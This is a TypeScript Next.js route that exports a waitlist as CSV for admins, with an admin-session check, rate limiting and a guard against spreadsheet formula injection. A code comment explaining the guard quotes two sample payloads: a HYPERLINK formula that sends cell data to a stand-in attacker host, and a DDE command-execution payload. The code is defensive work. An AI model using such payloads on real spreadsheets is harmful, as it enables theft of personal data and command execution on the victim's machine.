import { NextResponse } from "next/server"
import { prisma } from "@/lib/prisma"
import { isAdminSession } from "@/lib/auth/admin-auth"
import {
  checkRateLimit,
  getClientIp,
  rateLimitResponse,
  RATE_LIMITS,
} from "@/lib/auth/rate-limit"

export const dynamic = "force-dynamic"

function csvCell(v: string | null) {
  const s = v ?? ""
  // Formula injection guard. `college` and `source` arrive from POST
  // /api/waitlist, which is public and unauthenticated — anyone can put
  // `=HYPERLINK("https://evil.tld/?x="&A1,"Click")` or a `=cmd|'/c calc'!A1`
  // DDE payload in there. RFC-4180 quoting alone does not stop it: Excel and
  // Sheets evaluate a cell that *starts* with = + - @ (or tab/CR) regardless
  // of quoting, and it would evaluate in the session of whoever opens the
  // export — an admin, holding the rest of the waitlist's PII.
  //
  // Prefixing an apostrophe forces the cell to text. It is visible in the
  // spreadsheet, which is the correct tradeoff: an admin seeing '=... knows
  // someone tried something.
  const guarded = /^[=+\-@\t\r]/.test(s) ? `'${s}` : s
  return /[",\n]/.test(guarded) ? `"${guarded.replace(/"/g, '""')}"` : guarded
}

export async function GET(req: Request) {
  if (!(await isAdminSession())) {
    return NextResponse.json({ error: "Unauthorized" }, { status: 401 })
  }

  // IP-based: admin auth is the real gate, this just caps repeated exports.
  const limit = checkRateLimit(
    `${getClientIp(req)}:admin:waitlist-export`,
    RATE_LIMITS.read.limit,
    RATE_LIMITS.read.windowMs
  )
  if (!limit.allowed) return rateLimitResponse(limit)

  try {
    const entries = await prisma.waitlistEntry.findMany({
      orderBy: { createdAt: "asc" },
    })
    const rows = [
      "email,stream,college,source,created_at",
      ...entries.map((e) =>
        [
          csvCell(e.email),
          csvCell(e.stream),
          csvCell(e.college),
          csvCell(e.source),
          e.createdAt.toISOString(),
        ].join(",")
      ),
    ]
    return new NextResponse(rows.join("\n"), {
      headers: {
        "Content-Type": "text/csv; charset=utf-8",
        "Content-Disposition": `attachment; filename="vespor-waitlist-${new Date().toISOString().slice(0, 10)}.csv"`,
      },
    })
  } catch (err) {
    console.error("Waitlist export failed:", err)
    return NextResponse.json({ error: "Export failed" }, { status: 500 })
  }
}
